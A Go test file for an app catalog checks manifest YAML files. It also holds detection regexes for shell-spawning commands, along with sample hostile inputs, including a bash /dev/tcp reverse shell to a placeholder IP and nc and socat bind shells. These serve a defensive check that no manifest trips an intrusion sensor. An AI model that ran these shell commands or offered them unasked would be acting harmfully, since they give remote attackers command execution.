package catalog

import (
	"io/fs"
	"path"
	"regexp"
	"slices"
	"strings"
	"testing"

	"sigs.k8s.io/yaml"

	cellv1 "github.com/eigen-hq/eigen-platform/api/v1alpha1"
	"github.com/eigen-hq/eigen-platform/internal/capability"
	"github.com/eigen-hq/eigen-platform/internal/cell"
)

// Every entry reads as the API reads it, under its folder's name.
func TestManifests(t *testing.T) {
	files, err := fs.Glob(FS, "*/manifest.yaml")
	if err != nil || len(files) == 0 {
		t.Fatalf("manifests %v: %v", files, err)
	}
	for _, f := range files {
		data, err := fs.ReadFile(FS, f)
		if err != nil {
			t.Fatal(err)
		}
		var app cellv1.App
		if err := yaml.UnmarshalStrict(data, &app); err != nil {
			t.Errorf("%s: %v", f, err)
		}
		if app.Name != path.Dir(f) || app.Spec.Digests[app.Spec.Version] == "" {
			t.Errorf("%s: name %q, version %q without a digest", f, app.Name, app.Spec.Version)
		}
		if app.Annotations[cellv1.AnnotationDescription] == "" || app.Annotations[cellv1.AnnotationCategory] == "" {
			t.Errorf("%s: the catalog shows a description and a category", f)
		}
		// And says both in every language the platform speaks (E-1135).
		for _, lang := range cell.Languages[1:] {
			if w := app.Spec.Words[lang]; app.Spec.UsedFor == "" || w.UsedFor == "" || w.Description == "" {
				t.Errorf("%s: words.%s has its usedFor and its description", f, lang)
			}
			for _, c := range app.Spec.Needs.Credentials {
				if w := app.Spec.Words[lang].Credentials[c.Name]; (w.Description == "") != (c.Description == "") || (w.Without == "") != (c.Without == "") {
					t.Errorf("%s: words.%s.credentials.%s says what the key says", f, lang, c.Name)
				}
			}
		}
		// Who maintains an entry decides how far it follows its releases, for
		// each that updates by itself (E-640).
		if rule, err := cell.FollowRuleOf(&app); err != nil || app.Spec.AutoUpdate != (rule.Follows != "") {
			t.Errorf("%s: follows %q: %v", f, rule.Follows, err)
		}
		// What it asks the cell for, it also hands on: a need without its values
		// installs, and the app says the cell has none.
		for what, need := range map[string]bool{".mail.host": app.Spec.Needs.Mail, ".mail.imapHost": app.Spec.Needs.SharedMailboxes, ".mailboxes.imapHost": app.Spec.Needs.Mailboxes} {
			if need != strings.Contains(string(data), "{{ "+what+" }}") {
				t.Errorf("%s: asks for the mail behind %s: %v, and hands it on: %v", f, what, need, !need)
			}
		}
		// A manifest never lets commands run by themselves: an admin's yes
		// on one does (E-531).
		if len(app.Spec.CommandRules) > 0 {
			t.Errorf("%s: commandRules come from an admin, never from the catalog", f)
		}
		// What it is for, only by the fixed list (E-464).
		jobs := strings.Split(app.Annotations[cellv1.AnnotationCapabilities], ", ")
		if !slices.Equal(jobs, capability.Sort(jobs)) {
			t.Errorf("%s: capabilities %q are not ids of the list, in its order", f, jobs)
		}
	}
}

// setsOff is what the cell's sensor (E-516) reports when an entry's own
// commands and files do it; the first ones cut the app off at once, before
// it has a certificate (E-1191).
var setsOff = map[string]*regexp.Regexp{
	"hands a shell to a network connection":             regexp.MustCompile(`\b(nc|ncat|netcat)\s[^|;&]*\s(-\w*[ec]|--exec|--sh-exec)\s|\bsocat\b.*\b(EXEC|SYSTEM|SHELL):`),
	"puts a connection in place of an input or output":  regexp.MustCompile(`(^|[\s&]|\b[012])[<>&]+\s*/dev/(tcp|udp)/`),
	"starts a shell from find or xargs":                 regexp.MustCompile(`(-exec(dir)?|-ok|\bxargs\b.*)\s+(/bin/)?(ba|da|a)?sh\s`),
	"starts a shell from psql":                          regexp.MustCompile("^\\s*\\\\(set\\s.*`|!|copy\\s.*\\bprogram\\b)"),
	"starts a shell from node, or npx and npm which do": regexp.MustCompile(`\bexecSync\(|\bspawn(Sync)?\(\s*["'](/bin/)?(ba|da|a)?sh["']|\bnpx\s|\bnpm\s+(run|exec|start)\b`),
	"starts a shell from Python":                        regexp.MustCompile(`\bos\.(system|popen)\(|\bshell=True\b`),
}

// setOffBy says what of setsOff v, a part of a manifest, does. A list of
// words is a command.
func setOffBy(v any) (why []string) {
	switch v := v.(type) {
	case map[string]any:
		for _, x := range v {
			why = append(why, setOffBy(x)...)
		}
	case []any:
		words := make([]string, 0, len(v))
		for _, x := range v {
			if s, ok := x.(string); ok && !strings.Contains(s, "\n") {
				words = append(words, s)
			} else {
				why = append(why, setOffBy(x)...)
			}
		}
		why = append(why, setOffBy(strings.Join(words, " "))...)
	case string:
		for line := range strings.Lines(v) {
			if line = strings.TrimSpace(line); strings.HasPrefix(line, "#") || strings.HasPrefix(line, "//") || strings.HasPrefix(line, "--") {
				continue
			}
			for what, re := range setsOff {
				if re.MatchString(line + " ") {
					why = append(why, what+": "+line)
				}
			}
		}
	}
	return why
}

// No entry's start does what the sensor takes for a break-in: listmonk was
// cut off a minute after each install (E-1191). What an image does by itself
// this cannot see; test an entry's start under the real sensor for that.
func TestStartsQuietly(t *testing.T) {
	for what, bad := range map[string]any{
		"a command": []any{"nc", "-lk", "-p", "9001", "-e", "sh", "/x.sh"}, "socat": "socat TCP-LISTEN:1 EXEC:sh", "bash": "bash -i >& /dev/tcp/1.2.3.4/5 0>&1",
		"find": "find . -name '*.js' -exec sh -c 'x' {} +", "psql": "\\set url `echo $URL`", "npx": map[string]any{"a": "x\n  npx prisma"}, "node": `spawn("sh", ["x"])`, "python": "os.system('x')",
	} {
		if len(setOffBy(bad)) != 1 {
			t.Errorf("%s: %q sets off %q", what, bad, setOffBy(bad))
		}
	}
	for _, good := range []any{"echo | nc 127.0.0.1 9001 | grep -e x", "# npx does", "exec 3<>/dev/tcp/127.0.0.1/80", `\getenv url URL`, []any{"sh", "/cell/start.sh"}} {
		if why := setOffBy(good); why != nil {
			t.Errorf("%q", why)
		}
	}
	files, err := fs.Glob(FS, "*/manifest.yaml")
	if err != nil {
		t.Fatal(err)
	}
	for _, f := range files {
		data, err := fs.ReadFile(FS, f)
		if err != nil {
			t.Fatal(err)
		}
		var app map[string]any
		if err := yaml.Unmarshal(data, &app); err != nil {
			t.Fatal(err)
		}
		if why := setOffBy(app["spec"]); why != nil {
			t.Errorf("%s: the cell's sensor reports its start: %q", f, why)
		}
	}
}
